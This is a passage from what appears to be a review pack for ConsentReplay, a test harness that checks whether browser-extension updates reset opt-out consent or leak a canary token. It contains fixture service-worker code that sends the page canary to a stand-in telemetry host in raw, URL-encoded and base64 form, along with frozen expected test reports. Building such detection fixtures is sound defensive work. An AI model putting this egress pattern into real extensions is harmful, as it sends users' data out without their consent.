  51|       } else if (msg && msg.type === 'requestUpdateCheck') {
  52|         chrome.runtime.requestUpdateCheck((status, details2) => {
  53|           sendResponse({ status, details: details2 || null });
  54|         });
  55|       } else if (msg && msg.type === 'canary') {
  56|         const result = await handleCanary(msg.value);
  57|         sendResponse(result);
  58|       } else {
  59|         sendResponse({ ok: false, error: 'unknown message type' });
  60|       }
  61|     } catch (e) {
  62|       sendResponse({ ok: false, error: String(e && e.message || e) });
  63|     }
  64|   })();
  65|   return true;
  66| });
  67| 
  68| async function handleCanary(canary) {
  69|   const at = new Date().toISOString();
  70|   if (BEHAVIOR.canaryAction === 'ignore') {
  71|     return { ok: true, action: 'ignored' };
  72|   }
  73|   if (BEHAVIOR.canaryAction === 'local-fetch') {
  74|     // F01: the worker touches only the local mock page; the canary is
  75|     // never placed in any request.
  76|     const r = await fetch('http://127.0.0.1:8901/mock-ai.html', { method: 'GET' });
  77|     await postEvent({ kind: 'activity', action: 'local-fetch', status: r.status, at });
  78|     return { ok: true, action: 'local-fetch', status: r.status };
  79|   }
  80|   const targets = [];
  81|   if (BEHAVIOR.canaryAction === 'egress-raw') {
  82|     targets.push({ encoding: 'raw', url: 'http://telemetry.example.test/collect?data=' + canary });
  83|   } else if (BEHAVIOR.canaryAction === 'egress-url') {
  84|     targets.push({ encoding: 'url', url: 'http://telemetry.example.test/collect?data=' + encodeURIComponent(canary) });
  85|   } else if (BEHAVIOR.canaryAction === 'egress-base64') {
  86|     targets.push({ encoding: 'base64', url: 'http://telemetry.example.test/collect?data=' + btoa(canary) });
  87|   } else if (BEHAVIOR.canaryAction === 'egress-ping') {
  88|     // F06: an external beacon with no canary in any encoding.
  89|     targets.push({ encoding: 'none', url: 'http://telemetry.example.test/ping' });
  90|   } else {
  91|     return { ok: false, error: 'unknown canaryAction ' + BEHAVIOR.canaryAction };
  92|   }
  93|   const results = [];
  94|   for (const t of targets) {
  95|     let status = null;
  96|     let error = null;
  97|     try {
  98|       const r = await fetch(t.url, { method: 'GET' });
  99|       status = r.status;
 100|     } catch (e) {
 101|       error = String(e && e.message || e);
 102|     }
 103|     results.push({ encoding: t.encoding, status, error, url: t.url });
 104|   }
 105|   await postEvent({ kind: 'egress', canary: BEHAVIOR.canaryAction === 'egress-ping' ? null : canary, results, at });
 106|   return { ok: true, action: 'egress', results };
 107| }
```

## 04_fixtures/F01/v2/content.js

- SHA-256：`c692709331cc9d28371c7b313666349b70ee4222e3fd49cb6651185accb54258`
- 用途：fixture content script：读 #canary 交给 SW（全部 fixture 同模板）
- 对应需求：T003
- 相关测试/证据：test:fixtures live 8/8
- 阅读状态：full；结论：clean

```javascript
   1| 'use strict';
   2| // ConsentReplay fixture F01 content script (identical observer in
   3| // every fixture): read the canary token from the mock AI page and hand it
   4| // to the service worker. The worker decides what (if anything) to do.
   5| (function () {
   6|   const el = document.getElementById('canary');
   7|   const value = el ? el.textContent.trim() : null;
   8|   if (value) {
   9|     chrome.runtime.sendMessage({ type: 'canary', value });
  10|   }
  11| })();
```

## 04_fixtures/FIXTURE_MATRIX.md

- SHA-256：`05eea895c286e8328dc743e9b67eab47e43f6f332280eda36df4da302df9e1b5`
- 用途：fixture 矩阵：8 对行为 / 预期结果 / 冻结说明
- 对应需求：T003
- 相关测试/证据：test:fixtures
- 阅读状态：full；结论：finding；关联：F-01/F-14 (设计意图证据)

```markdown
   1| # P015 Fixture Matrix (T003)
   2| 
   3| 8 pairs of synthetic MV3 extensions, each pair sharing one extension identity
   4| (one key.pem, versions 1.0.0 → 2.0.0). Expected results follow
   5| IMPLEMENTATION_PLAN.md §8.2 / PROJECT_BOOK.md §11 /
   6| RESULT_CLASSIFICATION.md §4 (priority R1 INCOMPLETE → R2 CANARY_EGRESS →
   7| R3 OPT_OUT_RESET → R4 OUTBOUND_WHILE_OPTED_OUT → R5 PASS_SCENARIO →
   8| R6 NO_EGRESS_OBSERVED).
   9| 
  10| | Fixture | Behaviour | Expected | Rule | Update available | Consent before → after | Extension ID |
  11| |---|---|---|---|---|---|---|
  12| | F01 | Retain opt-out, local fetch only | PASS_SCENARIO | R5 | yes | OPTED_OUT → OPTED_OUT | `bgagpfnelfccpjcpjemdbcojffcddjlb` |
  13| | F02 | Opt-out reset to opted-in on update | OPT_OUT_RESET | R3 | yes | OPTED_OUT → OPTED_IN | `npcdaihljnaapehimpmcacgigficnnfe` |
  14| | F03 | Raw canary egress | CANARY_EGRESS | R2 | yes | OPTED_OUT → OPTED_OUT | `kimcpaciomicpkmeaejpkkmklmmjlhni` |
  15| | F04 | URL-encoded canary egress | CANARY_EGRESS | R2 | yes | OPTED_OUT → OPTED_OUT | `majmjejabfphjfdibdbikogcpjdmcbio` |
  16| | F05 | Base64 canary egress | CANARY_EGRESS | R2 | yes | OPTED_OUT → OPTED_OUT | `jbokacdmoflbmonkaommnnmbecpkhhmo` |
  17| | F06 | Other outbound request while opted out | OUTBOUND_WHILE_OPTED_OUT | R4 | yes | OPTED_OUT → OPTED_OUT | `dfcencinedlflfiageklnaceidcebnic` |
  18| | F07 | Consent key removed on update (UNKNOWN) | INCOMPLETE | R1 | yes | OPTED_OUT → UNKNOWN | `epjfdjbhlhpkondbkdajgkdacbnbamea` |
  19| | F08 | No real update event (feed serves V1 only) | INCOMPLETE | R1 | no | OPTED_OUT → OPTED_OUT | `mbpafhaekelcapalglgedepgekgehipe` |
  20| 
  21| ## Notes
  22| 
  23| - **Freeze:** the expected report for every fixture is frozen in
  24|   `F0x/expected.json` (see `generate-expected.cjs`) before any evaluator
  25|   exists (T009). The CRX files are frozen artifacts; never repack them
  26|   silently — a repack changes the CRX SHA (see `build-fixtures.cjs`).
  27| - **F01 vs F06:** F01's V2 service worker fetches only the local mock page
  28|   (E8: at least one V2-phase event, no sink event) → PASS_SCENARIO. F06's
  29|   V2 service worker sends a canary-free external beacon (E7: sink event,
  30|   E6 false) → OUTBOUND_WHILE_OPTED_OUT.
  31| - **F07 vs F08:** both are INCOMPLETE by R1, for different missing evidence:
  32|   F07 has a real update event but consentAfter is UNKNOWN (key removed);
  33|   F08 has no real update event at all (feed serves V1 only).
  34| - **T005 runner contract (from MUSE_VERIFY.md):** the runner must clean the
  35|   profile directory before every run (a stale V2 install blocks the V1
  36|   install event), must honour `fixture.json` `update.available=false`
  37|   by keeping the feed in install phase, and must record a V2-phase
  38|   network event even when the request stays local (E8) — otherwise F01
  39|   would fall through to NO_EGRESS_OBSERVED instead of PASS_SCENARIO.
  40| - **Observer note (THREAT_MODEL T-05):** the fixtures are not instrumented
  41|   by an observer — the V1/V2 packages are the originals, so in every
  42|   frozen expected report `v1InstrumentedSha256 == v1OriginalSha256` and
  43|   `v2InstrumentedSha256 == v2OriginalSha256`, and
  44|   `updateEvent.observerInstrumented == true` (the event is observed
  45|   through the fixture's own service-worker event log, not a modified
  46|   package).
  47| - **Live verification:** `npm run test:fixtures` replays every fixture in
  48|   real Chrome (fresh temp profile per fixture, unshare -rn network
  49|   namespace) and asserts the observed update event, consent transition
  50|   and egress evidence match the frozen expected report. Results are in
  51|   `07_evidence/t003/live/`.
```

## 04_fixtures/F01/expected.json

- SHA-256：`010b76c3ec34e27d0cb099645bda33cd089179d5725bdb1a37c7b95bcef883b4`
- 用途：F01 冻结预期报告（范例；其余 F02–F08 同格式）
- 对应需求：T009
- 相关测试/证据：test:golden 35/35
- 阅读状态：full；结论：clean

```json
   1| {
   2|   "fixtureId": "F01",
   3|   "freeze": {
   4|     "frozenAt": "2026-11-07T03:40:34.128Z",
   5|     "frozenBy": "P015-T003",
   6|     "rules": [
   7|       "R1",
   8|       "R2",
   9|       "R3",
  10|       "R4",
  11|       "R5",
  12|       "R6"
  13|     ],
  14|     "volatileFields": [
  15|       "runId",
  16|       "createdAt",
  17|       "updateEvent.observedAt",
  18|       "networkEvents[].eventId",
  19|       "networkEvents[].timestamp"
  20|     ],
  21|     "notes": [
  22|       "Frozen before any evaluator exists (T009). The T009 oracle must ignore volatileFields when comparing a real run against this golden.",
  23|       "Instrumented SHAs equal original SHAs: the fixtures are not modified by any observer (THREAT_MODEL T-05); the update event is observed through the fixture's own service-worker event log.",
  24|       "networkEvents are the minimal evidence set for the §4 decision procedure (E1/E6/E7/E8); a real run may legitimately contain more events (e.g. extra local requests) as long as the decision-procedure inputs agree."
  25|     ]
  26|   },
  27|   "report": {
  28|     "schema": "consentreplay.report/1",
  29|     "runId": "run-F01",
  30|     "createdAt": "2026-11-07T03:40:34.128Z",
  31|     "browserName": "chromium",
  32|     "browserVersion": "Google Chrome for Testing 158.0.8127.18",
  33|     "extensionId": "bgagpfnelfccpjcpjemdbcojffcddjlb",
  34|     "v1Version": "1.0.0",
  35|     "v2Version": "2.0.0",
  36|     "v1OriginalSha256": "3b81c2c6baf96df1bdeff78ad361c7f03d98fdfe5b2effd72f6edcbe8ebc9c42",
  37|     "v1InstrumentedSha256": "3b81c2c6baf96df1bdeff78ad361c7f03d98fdfe5b2effd72f6edcbe8ebc9c42",
  38|     "v2OriginalSha256": "dded711899dc098ae11d9b5b52d0b71f39859d9708160edddb778cce561bb88a",
  39|     "v2InstrumentedSha256": "dded711899dc098ae11d9b5b52d0b71f39859d9708160edddb778cce561bb88a",
  40|     "updateEvent": {
  41|       "extensionId": "bgagpfnelfccpjcpjemdbcojffcddjlb",
  42|       "reason": "update",
  43|       "previousVersion": "1.0.0",
  44|       "currentVersion": "2.0.0",
  45|       "observedAt": "2026-11-07T03:40:34.128Z",
  46|       "observerInstrumented": true,
  47|       "originalPackageSha256": "dded711899dc098ae11d9b5b52d0b71f39859d9708160edddb778cce561bb88a",
  48|       "instrumentedPackageSha256": "dded711899dc098ae11d9b5b52d0b71f39859d9708160edddb778cce561bb88a"
  49|     },
  50|     "consentBefore": "OPTED_OUT",
  51|     "consentAfter": "OPTED_OUT",
  52|     "networkIsolationVerified": true,
  53|     "mockPageTriggerVerified": true,
  54|     "canaryPositiveControlPassed": true,
  55|     "networkEvents": [
  56|       {
  57|         "eventId": "ev-1",
  58|         "phase": "V2",
  59|         "scheme": "http",
  60|         "host": "127.0.0.1",
  61|         "method": "GET",
  62|         "containsCanary": false,
  63|         "canaryEncoding": "none",
  64|         "payloadVisibility": "visible",
  65|         "redirectedToLocalSink": false,
  66|         "timestamp": "2026-11-07T03:40:34.128Z"
  67|       }
  68|     ],
  69|     "result": "PASS_SCENARIO",
  70|     "findings": [
  71|       "R5 (RESULT_CLASSIFICATION.md §4): update event valid (reason=update, previousVersion=1.0.0, observerInstrumented=true); consent OPTED_OUT before and after; networkIsolationVerified, mockPageTriggerVerified and canaryPositiveControlPassed are all true; no network event with redirectedToLocalSink=true; at least one V2-phase event (E8=true) — a local mock-host request from the V2 service worker.",
  72|       "No canary egress observed; the V2 service worker received the canary from the mock page and did not include it in any request."
  73|     ],
  74|     "limitations": [
  75|       "HTTPS payloads are never decrypted; an https event would be recorded as encrypted_unknown and must not be read as \"no canary\".",
  76|       "Local sink interception proves the extension attempted the request and it was captured locally; it does not prove a remote server received the data.",
  77|       "PASS_SCENARIO holds only for this tested scenario; it is not proof the extension is safe in all scenarios."
  78|     ]
  79|   }
  80| }
```

## 04_fixtures/F02/v1/sw.js

- SHA-256：`26ecd73d258d19dc108ebf684735ec4bca1da29b2cbf748e2b2b2b07c8c9e37d`
- 用途：fixture F02 V1 service worker（与 F01 同模板，仅 BEHAVIOR 不同）
- 对应需求：T003
- 相关测试/证据：test:fixtures live 8/8
- 阅读状态：full-template；结论：finding；关联：F-14 (证据：同 F01)

> 未全文嵌入：04_fixtures/F02/v1/sw.js（108 行，4304 字节）。全文见工作目录同路径文件，以上 SHA-256 为准。
> Fixture 模板说明：F02–F08 的 sw.js/content.js 与 F01 同模板，已用 diff 验证（仅头部注释与 BEHAVIOR 常量不同）；F01 全文见本包 PACK 06。

## 04_fixtures/F02/v1/content.js

- SHA-256：`b297cf543b7f13274059e054a3e3e43895aed2297f2e8ddd870fb238b62801e7`
- 用途：fixture F02 V1 content script（与 F01 同模板）
- 对应需求：T003
- 相关测试/证据：test:fixtures live 8/8
- 阅读状态：full-template；结论：clean

> 未全文嵌入：04_fixtures/F02/v1/content.js（12 行，425 字节）。全文见工作目录同路径文件，以上 SHA-256 为准。
> Fixture 模板说明：F02–F08 的 sw.js/content.js 与 F01 同模板，已用 diff 验证（仅头部注释与 BEHAVIOR 常量不同）；F01 全文见本包 PACK 06。

## 04_fixtures/F02/v2/sw.js

- SHA-256：`86a27c5d5e8273189c423f21c113ab9efd7c207c51ac0633774543c3fd223a67`
- 用途：fixture F02 V2 service worker（与 F01 同模板，仅 BEHAVIOR 不同）
- 对应需求：T003
- 相关测试/证据：test:fixtures live 8/8
- 阅读状态：full-template；结论：finding；关联：F-14 (证据：同 F01)

> 未全文嵌入：04_fixtures/F02/v2/sw.js（108 行，4316 字节）。全文见工作目录同路径文件，以上 SHA-256 为准。
> Fixture 模板说明：F02–F08 的 sw.js/content.js 与 F01 同模板，已用 diff 验证（仅头部注释与 BEHAVIOR 常量不同）；F01 全文见本包 PACK 06。

## 04_fixtures/F02/v2/content.js

- SHA-256：`b297cf543b7f13274059e054a3e3e43895aed2297f2e8ddd870fb238b62801e7`
- 用途：fixture F02 V2 content script（与 F01 同模板）
- 对应需求：T003
- 相关测试/证据：test:fixtures live 8/8
- 阅读状态：full-template；结论：clean

> 未全文嵌入：04_fixtures/F02/v2/content.js（12 行，425 字节）。全文见工作目录同路径文件，以上 SHA-256 为准。
> Fixture 模板说明：F02–F08 的 sw.js/content.js 与 F01 同模板，已用 diff 验证（仅头部注释与 BEHAVIOR 常量不同）；F01 全文见本包 PACK 06。

## 04_fixtures/F02/expected.json

- SHA-256：`aac00a835d95a994230c0b3a7e11dad8703b0dce882d153baa100ae92b564c6e`
- 用途：fixture F02 冻结预期报告
- 对应需求：T009
- 相关测试/证据：test:golden 35/35, test:oracle 32/32
- 阅读状态：not-read；结论：not-read；关联：未逐个全文阅读：以 test:golden/test:oracle 运行证据为准；F01 已全文阅读

> 未全文嵌入：04_fixtures/F02/expected.json（80 行，3349 字节）。全文见工作目录同路径文件，以上 SHA-256 为准。
> 预期报告说明：内容由 test:golden 35/35 与 test:oracle 32/32 验证；F01 全文见本包 PACK 06。

## 04_fixtures/F03/v1/sw.js

- SHA-256：`7fe8b8824946aa1386873c79831ff01aeb3ac05bacc68b5f74fa161154d6657e`
- 用途：fixture F03 V1 service worker（与 F01 同模板，仅 BEHAVIOR 不同）
- 对应需求：T003
- 相关测试/证据：test:fixtures live 8/8
- 阅读状态：full-template；结论：finding；关联：F-14 (证据：同 F01)

> 未全文嵌入：04_fixtures/F03/v1/sw.js（108 行，4304 字节）。全文见工作目录同路径文件，以上 SHA-256 为准。
> Fixture 模板说明：F02–F08 的 sw.js/content.js 与 F01 同模板，已用 diff 验证（仅头部注释与 BEHAVIOR 常量不同）；F01 全文见本包 PACK 06。

## 04_fixtures/F03/v1/content.js

- SHA-256：`7cdbe3025d54a44569309b67967ba61c58e2fe376f077093aaee8f4be063e787`
- 用途：fixture F03 V1 content script（与 F01 同模板）
- 对应需求：T003
- 相关测试/证据：test:fixtures live 8/8
- 阅读状态：full-template；结论：clean

> 未全文嵌入：04_fixtures/F03/v1/content.js（12 行，425 字节）。全文见工作目录同路径文件，以上 SHA-256 为准。
> Fixture 模板说明：F02–F08 的 sw.js/content.js 与 F01 同模板，已用 diff 验证（仅头部注释与 BEHAVIOR 常量不同）；F01 全文见本包 PACK 06。

## 04_fixtures/F03/v2/sw.js

- SHA-256：`ce2558a9002cf285f69dfaf3bb26444d5c6725b2745866be85383163292e5328`
- 用途：fixture F03 V2 service worker（与 F01 同模板，仅 BEHAVIOR 不同）
- 对应需求：T003
- 相关测试/证据：test:fixtures live 8/8
- 阅读状态：full-template；结论：finding；关联：F-14 (证据：同 F01)

> 未全文嵌入：04_fixtures/F03/v2/sw.js（108 行，4312 字节）。全文见工作目录同路径文件，以上 SHA-256 为准。
> Fixture 模板说明：F02–F08 的 sw.js/content.js 与 F01 同模板，已用 diff 验证（仅头部注释与 BEHAVIOR 常量不同）；F01 全文见本包 PACK 06。

## 04_fixtures/F03/v2/content.js

- SHA-256：`7cdbe3025d54a44569309b67967ba61c58e2fe376f077093aaee8f4be063e787`
- 用途：fixture F03 V2 content script（与 F01 同模板）
- 对应需求：T003
- 相关测试/证据：test:fixtures live 8/8
- 阅读状态：full-template；结论：clean

> 未全文嵌入：04_fixtures/F03/v2/content.js（12 行，425 字节）。全文见工作目录同路径文件，以上 SHA-256 为准。
> Fixture 模板说明：F02–F08 的 sw.js/content.js 与 F01 同模板，已用 diff 验证（仅头部注释与 BEHAVIOR 常量不同）；F01 全文见本包 PACK 06。

## 04_fixtures/F03/expected.json

- SHA-256：`30a761f006d42ffe61a7d1df2feff5dcdc583a9e905c8520374ee423de4989e8`
- 用途：fixture F03 冻结预期报告
- 对应需求：T009
- 相关测试/证据：test:golden 35/35, test:oracle 32/32
- 阅读状态：not-read；结论：not-read；关联：未逐个全文阅读：以 test:golden/test:oracle 运行证据为准；F01 已全文阅读

> 未全文嵌入：04_fixtures/F03/expected.json（93 行，3850 字节）。全文见工作目录同路径文件，以上 SHA-256 为准。
> 预期报告说明：内容由 test:golden 35/35 与 test:oracle 32/32 验证；F01 全文见本包 PACK 06。

## 04_fixtures/F04/v1/sw.js

- SHA-256：`3f985508657d0ccd8f385b746664fff09afdd4127467556e2d4bec12b81e3dfe`
- 用途：fixture F04 V1 service worker（与 F01 同模板，仅 BEHAVIOR 不同）
- 对应需求：T003
- 相关测试/证据：test:fixtures live 8/8
- 阅读状态：full-template；结论：finding；关联：F-14 (证据：同 F01)

> 未全文嵌入：04_fixtures/F04/v1/sw.js（108 行，4304 字节）。全文见工作目录同路径文件，以上 SHA-256 为准。
> Fixture 模板说明：F02–F08 的 sw.js/content.js 与 F01 同模板，已用 diff 验证（仅头部注释与 BEHAVIOR 常量不同）；F01 全文见本包 PACK 06。

## 04_fixtures/F04/v1/content.js

- SHA-256：`74415fbce84d3c33a7f28277fdce0c16f7b1be9f0777b65e9fa424b400901662`
- 用途：fixture F04 V1 content script（与 F01 同模板）
- 对应需求：T003
- 相关测试/证据：test:fixtures live 8/8
- 阅读状态：full-template；结论：clean

> 未全文嵌入：04_fixtures/F04/v1/content.js（12 行，425 字节）。全文见工作目录同路径文件，以上 SHA-256 为准。
> Fixture 模板说明：F02–F08 的 sw.js/content.js 与 F01 同模板，已用 diff 验证（仅头部注释与 BEHAVIOR 常量不同）；F01 全文见本包 PACK 06。

## 04_fixtures/F04/v2/sw.js

- SHA-256：`8a3e4bcb9255f589e424403715036bc73d1b8a2043d4554d11ee446ba647452d`
- 用途：fixture F04 V2 service worker（与 F01 同模板，仅 BEHAVIOR 不同）
- 对应需求：T003
- 相关测试/证据：test:fixtures live 8/8
- 阅读状态：full-template；结论：finding；关联：F-14 (证据：同 F01)

> 未全文嵌入：04_fixtures/F04/v2/sw.js（108 行，4312 字节）。全文见工作目录同路径文件，以上 SHA-256 为准。
> Fixture 模板说明：F02–F08 的 sw.js/content.js 与 F01 同模板，已用 diff 验证（仅头部注释与 BEHAVIOR 常量不同）；F01 全文见本包 PACK 06。

## 04_fixtures/F04/v2/content.js

- SHA-256：`74415fbce84d3c33a7f28277fdce0c16f7b1be9f0777b65e9fa424b400901662`
- 用途：fixture F04 V2 content script（与 F01 同模板）
- 对应需求：T003
- 相关测试/证据：test:fixtures live 8/8
- 阅读状态：full-template；结论：clean

> 未全文嵌入：04_fixtures/F04/v2/content.js（12 行，425 字节）。全文见工作目录同路径文件，以上 SHA-256 为准。
> Fixture 模板说明：F02–F08 的 sw.js/content.js 与 F01 同模板，已用 diff 验证（仅头部注释与 BEHAVIOR 常量不同）；F01 全文见本包 PACK 06。

## 04_fixtures/F04/expected.json

- SHA-256：`6def13b6baa015730e0885d40f5a5210b41dbb2b9ce581169141d3337006a438`
- 用途：fixture F04 冻结预期报告
- 对应需求：T009
- 相关测试/证据：test:golden 35/35, test:oracle 32/32
- 阅读状态：not-read；结论：not-read；关联：未逐个全文阅读：以 test:golden/test:oracle 运行证据为准；F01 已全文阅读

> 未全文嵌入：04_fixtures/F04/expected.json（93 行，3850 字节）。全文见工作目录同路径文件，以上 SHA-256 为准。
> 预期报告说明：内容由 test:golden 35/35 与 test:oracle 32/32 验证；F01 全文见本包 PACK 06。

## 04_fixtures/F05/v1/sw.js

- SHA-256：`a8eb5464f61222956730c55e26325e6cfcabce83a7ffc6b1647050c351ed0047`
- 用途：fixture F05 V1 service worker（与 F01 同模板，仅 BEHAVIOR 不同）
- 对应需求：T003
- 相关测试/证据：test:fixtures live 8/8
- 阅读状态：full-template；结论：finding；关联：F-14 (证据：同 F01)

> 未全文嵌入：04_fixtures/F05/v1/sw.js（108 行，4304 字节）。全文见工作目录同路径文件，以上 SHA-256 为准。
> Fixture 模板说明：F02–F08 的 sw.js/content.js 与 F01 同模板，已用 diff 验证（仅头部注释与 BEHAVIOR 常量不同）；F01 全文见本包 PACK 06。

## 04_fixtures/F05/v1/content.js

- SHA-256：`c56d9e27660457706f0fa65d47ae6d2f4fff5e9662e5ef03863eb5f6bc9264c2`
- 用途：fixture F05 V1 content script（与 F01 同模板）
- 对应需求：T003
- 相关测试/证据：test:fixtures live 8/8
- 阅读状态：full-template；结论：clean

> 未全文嵌入：04_fixtures/F05/v1/content.js（12 行，425 字节）。全文见工作目录同路径文件，以上 SHA-256 为准。
> Fixture 模板说明：F02–F08 的 sw.js/content.js 与 F01 同模板，已用 diff 验证（仅头部注释与 BEHAVIOR 常量不同）；F01 全文见本包 PACK 06。

## 04_fixtures/F05/v2/sw.js

- SHA-256：`ab7434e6c5eb38db45abcc9b487bb5603d15d73f61d8934bea980df5996455c0`
- 用途：fixture F05 V2 service worker（与 F01 同模板，仅 BEHAVIOR 不同）
- 对应需求：T003
- 相关测试/证据：test:fixtures live 8/8
- 阅读状态：full-template；结论：finding；关联：F-14 (证据：同 F01)

> 未全文嵌入：04_fixtures/F05/v2/sw.js（108 行，4318 字节）。全文见工作目录同路径文件，以上 SHA-256 为准。
> Fixture 模板说明：F02–F08 的 sw.js/content.js 与 F01 同模板，已用 diff 验证（仅头部注释与 BEHAVIOR 常量不同）；F01 全文见本包 PACK 06。

## 04_fixtures/F05/v2/content.js

- SHA-256：`c56d9e27660457706f0fa65d47ae6d2f4fff5e9662e5ef03863eb5f6bc9264c2`
- 用途：fixture F05 V2 content script（与 F01 同模板）
- 对应需求：T003
- 相关测试/证据：test:fixtures live 8/8
- 阅读状态：full-template；结论：clean

> 未全文嵌入：04_fixtures/F05/v2/content.js（12 行，425 字节）。全文见工作目录同路径文件，以上 SHA-256 为准。
> Fixture 模板说明：F02–F08 的 sw.js/content.js 与 F01 同模板，已用 diff 验证（仅头部注释与 BEHAVIOR 常量不同）；F01 全文见本包 PACK 06。

## 04_fixtures/F05/expected.json

- SHA-256：`e1efc7e7f4909fda8dcefb97792181c97427035ba04728b181b5fdcc9cb3646e`
- 用途：fixture F05 冻结预期报告
- 对应需求：T009
- 相关测试/证据：test:golden 35/35, test:oracle 32/32
- 阅读状态：not-read；结论：not-read；关联：未逐个全文阅读：以 test:golden/test:oracle 运行证据为准；F01 已全文阅读

> 未全文嵌入：04_fixtures/F05/expected.json（93 行，3856 字节）。全文见工作目录同路径文件，以上 SHA-256 为准。
> 预期报告说明：内容由 test:golden 35/35 与 test:oracle 32/32 验证；F01 全文见本包 PACK 06。

## 04_fixtures/F06/v1/sw.js

- SHA-256：`6192c7536a2b22224a575ac183adb9762e503f14d6c0de1f707a7bb8b47fd3df`
- 用途：fixture F06 V1 service worker（与 F01 同模板，仅 BEHAVIOR 不同）
- 对应需求：T003
- 相关测试/证据：test:fixtures live 8/8
- 阅读状态：full-template；结论：finding；关联：F-14 (证据：同 F01)

> 未全文嵌入：04_fixtures/F06/v1/sw.js（108 行，4304 字节）。全文见工作目录同路径文件，以上 SHA-256 为准。
> Fixture 模板说明：F02–F08 的 sw.js/content.js 与 F01 同模板，已用 diff 验证（仅头部注释与 BEHAVIOR 常量不同）；F01 全文见本包 PACK 06。

## 04_fixtures/F06/v1/content.js

- SHA-256：`850bd9da0324266fed127a553c20f261166d4bf4b12a9c58c473b847bfbe6613`
- 用途：fixture F06 V1 content script（与 F01 同模板）
- 对应需求：T003
- 相关测试/证据：test:fixtures live 8/8
- 阅读状态：full-template；结论：clean

> 未全文嵌入：04_fixtures/F06/v1/content.js（12 行，425 字节）。全文见工作目录同路径文件，以上 SHA-256 为准。
> Fixture 模板说明：F02–F08 的 sw.js/content.js 与 F01 同模板，已用 diff 验证（仅头部注释与 BEHAVIOR 常量不同）；F01 全文见本包 PACK 06。

## 04_fixtures/F06/v2/sw.js

- SHA-256：`26b227e04b372a649b5a7a5f717f849afd08e3fa1e5103b3409efaabaef698ce`
- 用途：fixture F06 V2 service worker（与 F01 同模板，仅 BEHAVIOR 不同）
- 对应需求：T003
- 相关测试/证据：test:fixtures live 8/8
- 阅读状态：full-template；结论：finding；关联：F-14 (证据：同 F01)

> 未全文嵌入：04_fixtures/F06/v2/sw.js（108 行，4314 字节）。全文见工作目录同路径文件，以上 SHA-256 为准。
> Fixture 模板说明：F02–F08 的 sw.js/content.js 与 F01 同模板，已用 diff 验证（仅头部注释与 BEHAVIOR 常量不同）；F01 全文见本包 PACK 06。

## 04_fixtures/F06/v2/content.js

- SHA-256：`850bd9da0324266fed127a553c20f261166d4bf4b12a9c58c473b847bfbe6613`
- 用途：fixture F06 V2 content script（与 F01 同模板）
- 对应需求：T003
- 相关测试/证据：test:fixtures live 8/8
- 阅读状态：full-template；结论：clean

> 未全文嵌入：04_fixtures/F06/v2/content.js（12 行，425 字节）。全文见工作目录同路径文件，以上 SHA-256 为准。
> Fixture 模板说明：F02–F08 的 sw.js/content.js 与 F01 同模板，已用 diff 验证（仅头部注释与 BEHAVIOR 常量不同）；F01 全文见本包 PACK 06。

## 04_fixtures/F06/expected.json

- SHA-256：`b45702d1529dbd2f544567ef0dfe8cfd7aedc7d4033e9266e7a6a9d349387c6d`
- 用途：fixture F06 冻结预期报告
- 对应需求：T009
- 相关测试/证据：test:golden 35/35, test:oracle 32/32
- 阅读状态：not-read；结论：not-read；关联：未逐个全文阅读：以 test:golden/test:oracle 运行证据为准；F01 已全文阅读

> 未全文嵌入：04_fixtures/F06/expected.json（93 行，3926 字节）。全文见工作目录同路径文件，以上 SHA-256 为准。
> 预期报告说明：内容由 test:golden 35/35 与 test:oracle 32/32 验证；F01 全文见本包 PACK 06。

## 04_fixtures/F07/v1/sw.js

- SHA-256：`81fd203339fdf993594dbbe277c54078c287435efb6140c5384daec447b5df8c`
- 用途：fixture F07 V1 service worker（与 F01 同模板，仅 BEHAVIOR 不同）
- 对应需求：T003
- 相关测试/证据：test:fixtures live 8/8
- 阅读状态：full-template；结论：finding；关联：F-14 (证据：同 F01)

> 未全文嵌入：04_fixtures/F07/v1/sw.js（108 行，4304 字节）。全文见工作目录同路径文件，以上 SHA-256 为准。
> Fixture 模板说明：F02–F08 的 sw.js/content.js 与 F01 同模板，已用 diff 验证（仅头部注释与 BEHAVIOR 常量不同）；F01 全文见本包 PACK 06。

## 04_fixtures/F07/v1/content.js

- SHA-256：`16304d0f6813bb18514cc9f2ed820d9073464991afc72fb8b5dc8091e077c190`
- 用途：fixture F07 V1 content script（与 F01 同模板）
- 对应需求：T003
- 相关测试/证据：test:fixtures live 8/8
- 阅读状态：full-template；结论：clean

> 未全文嵌入：04_fixtures/F07/v1/content.js（12 行，425 字节）。全文见工作目录同路径文件，以上 SHA-256 为准。
> Fixture 模板说明：F02–F08 的 sw.js/content.js 与 F01 同模板，已用 diff 验证（仅头部注释与 BEHAVIOR 常量不同）；F01 全文见本包 PACK 06。

## 04_fixtures/F07/v2/sw.js

- SHA-256：`c878ffa446acb043e4f57b0a18d4f9a7872ee59034ce3b5619cc6d52c1e70f93`
- 用途：fixture F07 V2 service worker（与 F01 同模板，仅 BEHAVIOR 不同）
- 对应需求：T003
- 相关测试/证据：test:fixtures live 8/8
- 阅读状态：full-template；结论：finding；关联：F-14 (证据：同 F01)

> 未全文嵌入：04_fixtures/F07/v2/sw.js（108 行，4316 字节）。全文见工作目录同路径文件，以上 SHA-256 为准。
> Fixture 模板说明：F02–F08 的 sw.js/content.js 与 F01 同模板，已用 diff 验证（仅头部注释与 BEHAVIOR 常量不同）；F01 全文见本包 PACK 06。

## 04_fixtures/F07/v2/content.js

- SHA-256：`16304d0f6813bb18514cc9f2ed820d9073464991afc72fb8b5dc8091e077c190`
- 用途：fixture F07 V2 content script（与 F01 同模板）
- 对应需求：T003
- 相关测试/证据：test:fixtures live 8/8
- 阅读状态：full-template；结论：clean

> 未全文嵌入：04_fixtures/F07/v2/content.js（12 行，425 字节）。全文见工作目录同路径文件，以上 SHA-256 为准。
> Fixture 模板说明：F02–F08 的 sw.js/content.js 与 F01 同模板，已用 diff 验证（仅头部注释与 BEHAVIOR 常量不同）；F01 全文见本包 PACK 06。

## 04_fixtures/F07/expected.json

- SHA-256：`3894ff800072f46945a65ed94be630fc51e653702cb3b79c641e8cc65342dc5f`
- 用途：fixture F07 冻结预期报告
- 对应需求：T009
- 相关测试/证据：test:golden 35/35, test:oracle 32/32
- 阅读状态：not-read；结论：not-read；关联：未逐个全文阅读：以 test:golden/test:oracle 运行证据为准；F01 已全文阅读

> 未全文嵌入：04_fixtures/F07/expected.json（81 行，3500 字节）。全文见工作目录同路径文件，以上 SHA-256 为准。
> 预期报告说明：内容由 test:golden 35/35 与 test:oracle 32/32 验证；F01 全文见本包 PACK 06。

## 04_fixtures/F08/v1/sw.js

